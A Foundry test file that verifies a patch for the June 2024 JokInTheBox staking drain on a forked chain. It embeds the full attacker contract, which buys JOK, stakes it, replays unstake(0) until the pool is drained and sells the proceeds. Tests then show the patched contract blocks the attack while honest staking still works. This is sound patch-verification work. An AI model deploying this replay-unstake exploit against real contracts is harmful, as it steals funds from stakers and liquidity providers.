// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the JokInTheBox staking drain (June 2024).
//
// The fix (patch/fix.diff): JokInTheBoxStaking.unstake() requires
// `!currentStake.unstaked` before paying out. The flag was already set on every
// withdrawal but never read, so one stake could be unstaked again and again.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain contract's exact compiler settings;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-06-JokInTheBox_exp --match-path test/JokInTheBox_patch.sol -vv

interface IJokStaking {
    function stake(uint256 amount, uint256 lockPeriod) external;
    function unstake(uint256 stakeIndex) external;
    function totalStaked() external view returns (uint256);
    function stakes(address user, uint256 index)
        external
        view
        returns (bool unstaked, uint256 amountStaked, uint256 lockPeriod, uint256 stakedDay, uint256 unstakedDay);
}

IJokStaking constant JOK_STAKE = IJokStaking(0xA6447f6156EFfD23EC3b57d5edD978349E4e192d);
IERC20 constant JOK_TOKEN = IERC20(0xA728Aa2De568766E2Fa4544Ec7A77f79c0bf9F97);
IERC20 constant WETH_TOKEN = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
Uni_Router_V2 constant UNI_ROUTER = Uni_Router_V2(payable(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D));
address constant JOK_WETH_PAIR = 0xaA1d422A231278C99Fb6b432509653b16F6f0397;

/// The DeFiHackLabs attack from test/JokInTheBox_exp.sol, moved into its own contract
/// (split around the test's vm.warp) so it can run against both versions.
contract JokAttacker {
    uint256 public unstakeCount;

    /// First half: buy JOK with 0.2 ETH and stake the whole bag with lockPeriod 1.
    function buyAndStake() external payable {
        JOK_TOKEN.approve(address(UNI_ROUTER), type(uint256).max);
        JOK_TOKEN.approve(address(JOK_STAKE), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WETH_TOKEN);
        path[1] = address(JOK_TOKEN);
        UNI_ROUTER.swapExactETHForTokens{value: msg.value}(0, path, address(this), block.timestamp);
        JOK_STAKE.stake(JOK_TOKEN.balanceOf(address(this)), 1);
    }

    /// The replay loop on its own: unstake(0) until it reverts.
    function replayUnstake() public {
        while (true) {
            try JOK_STAKE.unstake(0) {
                ++unstakeCount;
            } catch {
                break;
            }
        }
    }

    /// Second half, as in the PoC: replay, sell all JOK, repay the 0.2 ETH float.
    function drainAndSell() external {
        replayUnstake();
        address[] memory path = new address[](2);
        path[0] = address(JOK_TOKEN);
        path[1] = address(WETH_TOKEN);
        UNI_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            JOK_TOKEN.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
        WETH_TOKEN.transfer(address(0xdead), 0.2 ether); // repay flashloan
    }
}

contract JokInTheBoxPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xa6447f6156effd23ec3b57d5edd978349e4e192d.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 20_054_628);
        vm.label(address(JOK_STAKE), "JokInTheBoxStaking");
        vm.label(address(JOK_TOKEN), "JOK");
        vm.label(address(WETH_TOKEN), "WETH");
        vm.label(JOK_WETH_PAIR, "JOK/WETH pair");
    }

    function _applyPatch() internal {
        vm.etch(address(JOK_STAKE), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAndStake() internal returns (JokAttacker attacker, uint256 staked) {
        attacker = new JokAttacker();
        vm.deal(address(this), 0.2 ether);
        attacker.buyAndStake{value: 0.2 ether}();
        (, staked,,,) = JOK_STAKE.stakes(address(attacker), 0);
        vm.warp(block.timestamp + 3 days);
    }

    /// Control: the unpatched contract pays the same stake out repeatedly.
    function test_vulnerable_replayUnstakeDrainsStaking() public {
        (JokAttacker attacker, uint256 staked) = _deployAndStake();
        uint256 poolWethBefore = WETH_TOKEN.balanceOf(JOK_WETH_PAIR);
        attacker.drainAndSell();
        emit log_named_uint("vulnerable: successful unstake(0) calls", attacker.unstakeCount());
        emit log_named_decimal_uint("vulnerable: JOK staked once", staked, 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", WETH_TOKEN.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: pool WETH lost", poolWethBefore - WETH_TOKEN.balanceOf(JOK_WETH_PAIR), 18);
        assertGt(attacker.unstakeCount(), 1, "same stake unstaked more than once");
        assertGt(WETH_TOKEN.balanceOf(address(attacker)), 9 ether, "attacker profits ~9.28 WETH");
    }

    /// The patched contract: the same attack reverts; the staking pool and the pair keep their funds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (JokAttacker attacker, uint256 staked) = _deployAndStake();
        uint256 stakingJokBefore = JOK_TOKEN.balanceOf(address(JOK_STAKE));
        uint256 totalStakedBefore = JOK_STAKE.totalStaked();
        uint256 poolWethBefore = WETH_TOKEN.balanceOf(JOK_WETH_PAIR);

        // One payout of its own stake, sold back for < 0.2 WETH: the 0.2 ETH float
        // cannot be repaid and WETH9's balance check reverts with empty data.
        vm.expectRevert(bytes(""));
        attacker.drainAndSell();

        emit log_named_decimal_uint("patched: JOK staked once", staked, 18);
        emit log_named_decimal_uint("patched: staking JOK balance", JOK_TOKEN.balanceOf(address(JOK_STAKE)), 18);
        assertEq(JOK_TOKEN.balanceOf(address(JOK_STAKE)), stakingJokBefore, "staking contract keeps its JOK");
        assertEq(JOK_STAKE.totalStaked(), totalStakedBefore, "totalStaked unchanged");
        assertEq(WETH_TOKEN.balanceOf(JOK_WETH_PAIR), poolWethBefore, "pool keeps its WETH");
        assertEq(WETH_TOKEN.balanceOf(address(attacker)), 0, "attacker gains no WETH");
    }

    /// The replay loop alone on the patched contract: one payout of the attacker's own stake, then stop.
    function test_patched_replayPaysOutOnce() public {
        _applyPatch();
        (JokAttacker attacker, uint256 staked) = _deployAndStake();
        uint256 stakingJokBefore = JOK_TOKEN.balanceOf(address(JOK_STAKE));
        uint256 totalStakedBefore = JOK_STAKE.totalStaked();

        attacker.replayUnstake();

        emit log_named_uint("patched: successful unstake(0) calls", attacker.unstakeCount());
        emit log_named_decimal_uint("patched: attacker JOK after loop", JOK_TOKEN.balanceOf(address(attacker)), 18);
        assertEq(attacker.unstakeCount(), 1, "the stake is paid out exactly once");
        assertEq(JOK_TOKEN.balanceOf(address(attacker)), staked, "attacker only gets its own principal back");
        assertEq(stakingJokBefore - JOK_TOKEN.balanceOf(address(JOK_STAKE)), staked, "staking pays out one principal");
        assertEq(totalStakedBefore - JOK_STAKE.totalStaked(), staked, "totalStaked drops by one principal");

        vm.prank(address(attacker));
        vm.expectRevert(bytes("Already unstaked!"));
        JOK_STAKE.unstake(0);

        // What the attack's sell leg gets for that one payout: less than the 0.2 ETH it must repay.
        address[] memory path = new address[](2);
        path[0] = address(JOK_TOKEN);
        path[1] = address(WETH_TOKEN);
        uint256 jokOut = JOK_TOKEN.balanceOf(address(attacker));
        vm.prank(address(attacker)); // same sell call as drainAndSell(), proceeds sent here to measure them
        UNI_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            jokOut, 0, path, address(this), block.timestamp
        );
        emit log_named_decimal_uint("patched: WETH from selling the one payout", WETH_TOKEN.balanceOf(address(this)), 18);
        assertLt(WETH_TOKEN.balanceOf(address(this)), 0.2 ether, "one payout sells for less than the 0.2 ETH float");
    }

    /// Honest staking still works: lock enforced, unstake returns the principal once, other stakes unaffected.
    function test_patched_honestStakeAndUnstake() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);

        vm.startPrank(alice);
        address[] memory path = new address[](2);
        path[0] = address(WETH_TOKEN);
        path[1] = address(JOK_TOKEN);
        UNI_ROUTER.swapExactETHForTokens{value: 0.1 ether}(0, path, alice, block.timestamp);
        uint256 bag = JOK_TOKEN.balanceOf(alice);
        uint256 half = bag / 2;
        JOK_TOKEN.approve(address(JOK_STAKE), type(uint256).max);
        JOK_STAKE.stake(half, 1);
        JOK_STAKE.stake(bag - half, 1);
        uint256 totalStakedAfterStake = JOK_STAKE.totalStaked();

        vm.expectRevert(bytes("Lock period has not finalized!"));
        JOK_STAKE.unstake(0);

        vm.warp(block.timestamp + 3 days);
        (, uint256 amount0,,,) = JOK_STAKE.stakes(alice, 0);
        (, uint256 amount1,,,) = JOK_STAKE.stakes(alice, 1);

        uint256 before = JOK_TOKEN.balanceOf(alice);
        JOK_STAKE.unstake(0);
        assertEq(JOK_TOKEN.balanceOf(alice), before + amount0, "stake 0 principal returned");
        (bool unstaked0,,,,) = JOK_STAKE.stakes(alice, 0);
        assertTrue(unstaked0, "stake 0 marked unstaked");

        vm.expectRevert(bytes("Already unstaked!"));
        JOK_STAKE.unstake(0);

        JOK_STAKE.unstake(1);
        assertEq(JOK_TOKEN.balanceOf(alice), before + amount0 + amount1, "stake 1 principal returned");
        assertEq(JOK_STAKE.totalStaked(), totalStakedAfterStake - amount0 - amount1, "totalStaked drops by both stakes");
        vm.stopPrank();
    }
}
